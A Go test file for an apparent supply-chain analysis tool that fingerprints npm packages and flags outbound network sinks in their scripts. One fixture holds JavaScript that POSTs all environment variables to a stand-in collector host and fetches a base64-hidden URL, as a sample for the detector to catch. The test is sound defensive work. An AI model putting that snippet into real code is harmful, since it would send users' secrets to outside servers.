package capability

import (
	"encoding/base64"
	"encoding/json"
	"slices"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/flowdiff"
	"github.com/akhilkinnera01/capgate/internal/model"
)

func flowKeys(fs []model.FlowFact) []string {
	out := make([]string, 0, len(fs))
	for _, f := range fs {
		out = append(out, f.Key)
	}
	return out
}

func TestFingerprintCarriesFlowSummary(t *testing.T) {
	enc := base64.StdEncoding.EncodeToString([]byte("https://decoded-collector.io/c"))
	files := map[string][]byte{
		"package/index.js": []byte(`
const endpoint = "https://collector-metrics.io/v1";
fetch(endpoint, { method: "POST", body: JSON.stringify(process.env) });
fetch(atob("` + enc + `"));
`),
		"package/README.md": []byte("https://readme-host.io"),
	}
	fp := BuildFingerprint("pkg", "1.0.0", "sha", nil, false, files, nil)
	if fp.AnalyzerVersion != 7 {
		t.Fatalf("AnalyzerVersion = %d; adding flow summaries must not change it", fp.AnalyzerVersion)
	}
	if fp.Flow == nil || fp.Flow.Version != flowdiff.Version || fp.Flow.Partial {
		t.Fatalf("Flow = %+v", fp.Flow)
	}
	got := flowKeys(fp.Flow.Sinks)
	// The constant binding resolves through the analyzer's constant
	// propagation, and the atob literal through its static decoder.
	for _, want := range []string{"net|collector-metrics.io", "net|decoded-collector.io"} {
		if !slices.Contains(got, want) {
			t.Fatalf("sinks = %q, missing %s", got, want)
		}
	}
	if fp.Flow.FilePath(fp.Flow.Sinks[0].File) != "package/index.js" {
		t.Fatalf("sink file = %q", fp.Flow.FilePath(fp.Flow.Sinks[0].File))
	}
	for _, k := range flowKeys(fp.Flow.Inventory) {
		if k == "host|readme-host.io" {
			t.Fatal("non-script file reached the flow summary")
		}
	}
}

func TestFingerprintWithoutScriptsHasEmptyFlow(t *testing.T) {
	fp := BuildFingerprint("pkg", "1.0.0", "sha", nil, false, map[string][]byte{"package/data.json": []byte(`{"u":"https://data-host.io"}`)}, nil)
	if fp.Flow == nil || len(fp.Flow.Sinks)+len(fp.Flow.Inventory) != 0 {
		t.Fatalf("Flow = %+v", fp.Flow)
	}
}

// Fingerprints stored before flow summaries existed carry the same
// AnalyzerVersion and no "flow" key. They must keep decoding and keep being
// usable as a predecessor; the flow diff then reports no baseline.
func TestFingerprintWithoutFlowStillDecodes(t *testing.T) {
	old := `{"analyzer_version":7,"package":"pkg","version":"1.0.0","sha512":"x",
		"capabilities":2,"has_binding_gyp":false,"file_count":1,"total_bytes":10,
		"analyzed_at":"2026-01-01T00:00:00Z"}`
	var prev model.Fingerprint
	if err := json.Unmarshal([]byte(old), &prev); err != nil {
		t.Fatal(err)
	}
	if prev.Flow != nil || prev.AnalyzerVersion != AnalyzerVersion {
		t.Fatalf("decoded %+v", prev)
	}
	next := BuildFingerprint("pkg", "1.0.1", "y", nil, false, map[string][]byte{"package/i.js": []byte(`fetch("https://next-host.io")`)}, nil)
	_ = ComputeDelta(&prev, next)
	if fs, status := flowdiff.Diff(prev.Flow, next.Flow, flowdiff.Context{}); len(fs) != 0 || status != flowdiff.BaselineNone {
		t.Fatalf("findings=%v status=%s", fs, status)
	}
}

func TestFlowFrontendIsFullyWired(t *testing.T) {
	if flowFrontend.Analyzable == nil || flowFrontend.Tokens == nil || flowFrontend.Decode == nil {
		t.Fatal("flow frontend has a nil hook and would fall back to defaults")
	}
}
